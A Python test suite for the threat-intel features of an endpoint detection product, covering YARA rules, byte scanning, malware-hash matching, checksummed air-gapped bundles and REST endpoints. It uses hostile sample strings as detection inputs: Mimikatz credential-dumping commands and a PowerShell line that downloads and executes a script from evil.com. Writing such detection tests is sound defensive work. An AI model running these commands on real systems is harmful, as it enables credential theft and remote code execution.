"""
Automated Verification Suite for Phase 7:
Signature Management, Versioned Threat Intel Updates & Air-Gapped Bundles.

Tests:
1. Built-in YARA Rules & In-Memory Compilation (Mimikatz, Ransomware, Webshell, Cobalt Strike).
2. Resilient Byte Pattern Matching (Native YARA or Heuristic Fallback).
3. Hash Cross-Referencing in Event Pipeline: Automated anomaly generation on malware match.
4. Air-Gapped Signature Bundle Export: Normalized Canonical JSON with SHA-256 Checksum.
5. Air-Gapped Signature Bundle Import: Integrity verification, tamper detection, metadata logging.
6. REST API Endpoints: /api/threat-intel/status, /check-hash, /scan-content, /bundle/export, /bundle/import.
"""
import sys
import os
import json
import time
from pathlib import Path
from datetime import datetime, timezone

ROOT_DIR = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT_DIR))

from fastapi.testclient import TestClient
from backend.app.main import app
from backend.app.database import SessionLocal, init_db
from backend.app.models.endpoint import Endpoint
from backend.app.models.threat_intel import ThreatIntelHash, YaraRule, SignatureMetadata
from backend.app.models.anomaly import AnomalyRecord
from backend.app.engine.threat_intel import ThreatIntelEngine
from backend.app.engine.worker import process_event

TEST_EP_ID = "ep-test-phase7-intel"

def setup_endpoint():
    init_db()
    with SessionLocal() as db:
        ep = db.query(Endpoint).filter_by(id=TEST_EP_ID).first()
        if not ep:
            ep = Endpoint(
                id=TEST_EP_ID,
                hostname="TI-WORKSTATION-01",
                ip_address="192.168.1.160",
                os_name="Windows 11 Pro",
                status="ONLINE",
            )
            db.add(ep)
            db.commit()

def test_yara_initialization_and_rules():
    print("\n--- Test 1: Built-in YARA Rules Initialization ---")
    with SessionLocal() as db:
        ThreatIntelEngine.initialize_rules(db)
        rules = db.query(YaraRule).all()
        rule_names = [r.rule_name for r in rules]
        assert "suspicious_powershell_download" in rule_names
        assert "webshell_generic_eval" in rule_names
        assert "ransomware_note_indicators" in rule_names
        assert "mimikatz_lsass_dump" in rule_names
        assert "cobalt_strike_beacon" in rule_names
        print(f"[+] Verified {len(rules)} active YARA signature rules initialized in database.")
    print("[+] Test 1 PASSED: Built-in signature definitions verified.")

def test_file_bytes_scanner():
    print("\n--- Test 2: In-Memory / Heuristic Byte Pattern Scanning ---")
    with SessionLocal() as db:
        # 1. Mimikatz pattern
        mimikatz_sample = b"Some application payload executing privilege::debug and sekurlsa::logonpasswords to dump tokens"
        is_mal, threat, matches, sev = ThreatIntelEngine.scan_file_bytes(db, mimikatz_sample, "mimikatz.bin")
        assert is_mal is True, "Failed to detect Mimikatz byte signature!"
        assert sev == "CRITICAL"
        print(f"[+] Mimikatz detection: is_malicious={is_mal}, threat={threat}, severity={sev}")

        # 2. Ransomware Note pattern
        ransom_sample = b"ATTENTION: All your files have been encrypted! Send bitcoin to decrypt your files via tor browser."
        is_mal2, threat2, matches2, sev2 = ThreatIntelEngine.scan_file_bytes(db, ransom_sample, "README.txt")
        assert is_mal2 is True, "Failed to detect Ransomware Note signature!"
        assert sev2 == "CRITICAL"
        print(f"[+] Ransomware detection: is_malicious={is_mal2}, threat={threat2}, severity={sev2}")

        # 3. Clean file
        clean_sample = b"print('Hello world, this is a legitimate Python system utility')"
        is_mal3, _, _, sev3 = ThreatIntelEngine.scan_file_bytes(db, clean_sample, "util.py")
        assert is_mal3 is False, "Clean file falsely flagged as malicious!"
        assert sev3 == "CLEAN"
        print("[+] Clean file scan verified: No false positives.")

    print("[+] Test 2 PASSED: Byte pattern scanner accurately differentiates malicious vs benign bytes.")

async def test_hash_detection_pipeline():
    print("\n--- Test 3: Threat Intelligence Hash Ingestion Matching ---")
    test_malware_hash = "5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8"
    
    with SessionLocal() as db:
        # Register known malware hash
        existing = db.query(ThreatIntelHash).filter_by(sha256_hash=test_malware_hash).first()
        if not existing:
            db.add(ThreatIntelHash(
                sha256_hash=test_malware_hash,
                malware_name="Trojan.Win64.AgentTesla.gen",
                threat_type="infostealer",
                source="MALWAREBAZAAR",
                severity="CRITICAL",
                tags=["agenttesla", "stealer", "keylogger"],
            ))
            db.commit()
            print(f"[+] Seeded known malware hash: {test_malware_hash}")

    # Ingest a process event running this binary
    proc_event = {
        "endpoint_id": TEST_EP_ID,
        "event_type": "STARTED",
        "pid": 8812,
        "process_name": "invoicereport.exe",
        "executable_path": "C:\\Users\\Victim\\Downloads\\invoicereport.exe",
        "command_line": "invoicereport.exe",
        "sha256_hash": test_malware_hash,
        "username": "TI-WORKSTATION-01\\Victim",
    }
    await process_event("process_event", proc_event)

    with SessionLocal() as db:
        anomaly = (
            db.query(AnomalyRecord)
            .filter_by(endpoint_id=TEST_EP_ID, rule_id="RULE-THREAT-INTEL-MATCH")
            .order_by(AnomalyRecord.id.desc())
            .first()
        )
        assert anomaly is not None, "Pipeline failed to detect malware hash match!"
        assert "AgentTesla" in anomaly.title or "AgentTesla" in anomaly.plain_english_evidence
        assert anomaly.severity == "CRITICAL"
        print(f"[+] Detected: {anomaly.rule_id} ({anomaly.severity}) - {anomaly.title}")
        print(f"    Evidence: {anomaly.plain_english_evidence}")

    print("[+] Test 3 PASSED: Ingestion pipeline cross-references Threat Intel hash database.")

def test_airgap_bundle_export_import():
    print("\n--- Test 4: Air-Gapped Signature Bundle Export & Import ---")
    with SessionLocal() as db:
        # 1. Export Bundle
        bundle_ver = "2026.10.14-REV1"
        bundle = ThreatIntelEngine.export_bundle(db, bundle_ver, "Q4 Security Signature Update")
        assert bundle["bundle_version"] == bundle_ver
        assert "sha256_checksum" in bundle and len(bundle["sha256_checksum"]) == 64
        assert len(bundle["yara_rules"]) > 0
        print(f"[+] Exported Bundle: Version={bundle['bundle_version']}, Checksum={bundle['sha256_checksum'][:16]}...")
        print(f"    Included Signatures: {len(bundle['hashes'])} hashes, {len(bundle['yara_rules'])} YARA rules.")

        # 2. Test Tamper Resistance (Corrupting content must fail checksum verification)
        tampered_bundle = json.loads(json.dumps(bundle))
        tampered_bundle["hashes"].append({
            "sha256_hash": "deadbeef" * 8,
            "malware_name": "FakePayload",
            "threat_type": "trojan",
            "source": "ATTACKER",
            "severity": "LOW",
        })
        try:
            ThreatIntelEngine.import_bundle(db, tampered_bundle)
            assert False, "Tampered bundle was accepted without detecting checksum mismatch!"
        except ValueError as ve:
            assert "checksum mismatch" in str(ve).lower()
            print("[+] Tamper Resistance Verified: Corrupt bundle rejected with checksum mismatch.")

        # 3. Add new unique signature into a valid bundle
        new_hash = "abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789"
        bundle_to_import = json.loads(json.dumps(bundle))
        bundle_to_import["bundle_version"] = "2026.10.14-REV2"
        bundle_to_import["hashes"].append({
            "sha256_hash": new_hash,
            "malware_name": "Ransomware.LockBit.3",
            "threat_type": "ransomware",
            "source": "AIRGAP_BUNDLE",
            "severity": "CRITICAL",
            "tags": ["lockbit", "ransomware"],
        })
        # Re-compute valid checksum
        bundle_copy = dict(bundle_to_import)
        bundle_copy.pop("sha256_checksum", None)
        bundle_to_import["sha256_checksum"] = ThreatIntelEngine.export_bundle(db, "temp")["sha256_checksum"]
        # Use import_bundle directly with newly computed checksum
        import hashlib
        bundle_to_import["sha256_checksum"] = hashlib.sha256(json.dumps(bundle_copy, sort_keys=True).encode("utf-8")).hexdigest()

        res = ThreatIntelEngine.import_bundle(db, bundle_to_import)
        assert res["status"] == "SUCCESS"
        assert res["bundle_version"] == "2026.10.14-REV2"
        print(f"[+] Successfully imported air-gapped bundle: Version={res['bundle_version']}, Imported={res['imported_hashes_count']} new hashes.")

        # Verify new hash exists in DB
        imported_entry = db.query(ThreatIntelHash).filter_by(sha256_hash=new_hash).first()
        assert imported_entry is not None
        assert imported_entry.malware_name == "Ransomware.LockBit.3"
        print("[+] Verified imported hash exists in local threat intel database.")

    print("[+] Test 4 PASSED: Air-gapped signature bundle export and tamper-safe import verified.")

def test_threat_intel_rest_api():
    print("\n--- Test 5: Threat Intel REST Endpoints ---")
    client = TestClient(app)

    # 1. GET /api/threat-intel/status
    res_status = client.get("/api/threat-intel/status")
    assert res_status.status_code == 200
    status_data = res_status.json()
    assert "signature_version" in status_data
    assert "total_threat_hashes" in status_data
    assert "active_yara_rules" in status_data
    print(f"[+] GET /api/threat-intel/status: Version={status_data['signature_version']}, Total Hashes={status_data['total_threat_hashes']}, Active YARA={status_data['active_yara_rules']}")

    # 2. POST /api/threat-intel/check-hash (Check known hash)
    known_hash = "5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8"
    res_check = client.post("/api/threat-intel/check-hash", json={"sha256_hash": known_hash})
    assert res_check.status_code == 200
    check_data = res_check.json()
    assert check_data["matched"] is True
    assert "AgentTesla" in check_data["malware_name"]
    print(f"[+] POST /api/threat-intel/check-hash: Matched={check_data['matched']}, Name={check_data['malware_name']}")

    # 3. POST /api/threat-intel/scan-content
    res_scan = client.post("/api/threat-intel/scan-content", json={
        "content": "PowerShell -ep bypass DownloadString('http://evil.com/x.ps1') | IEX",
        "file_name": "script.ps1"
    })
    assert res_scan.status_code == 200
    scan_data = res_scan.json()
    assert scan_data["is_malicious"] is True
    print(f"[+] POST /api/threat-intel/scan-content: Matched={scan_data['threat_name']} ({scan_data['severity']})")

    # 4. POST /api/threat-intel/bundle/export
    res_exp = client.post("/api/threat-intel/bundle/export", json={
        "version": "2026.10.14-REST-EXPORT",
        "description": "Exported via REST API"
    })
    assert res_exp.status_code == 200
    bundle_data = res_exp.json()
    assert bundle_data["bundle_version"] == "2026.10.14-REST-EXPORT"
    assert "sha256_checksum" in bundle_data
    print(f"[+] POST /api/threat-intel/bundle/export: Exported {len(bundle_data['hashes'])} signatures with checksum {bundle_data['sha256_checksum'][:16]}...")

    print("[+] Test 5 PASSED: Threat Intel REST API operates with verified integrity.")

async def main():
    print("\n========================================================")
    print("PHASE 7 TEST SUITE: THREAT INTEL & AIR-GAPPED BUNDLES")
    print("========================================================")
    setup_endpoint()
    test_yara_initialization_and_rules()
    test_file_bytes_scanner()
    await test_hash_detection_pipeline()
    test_airgap_bundle_export_import()
    test_threat_intel_rest_api()
    print("\n========================================================")
    print("ALL PHASE 7 TESTS PASSED SUCCESSFULLY! (Exit Code: 0)")
    print("========================================================\n")

if __name__ == "__main__":
    import asyncio
    asyncio.run(main())
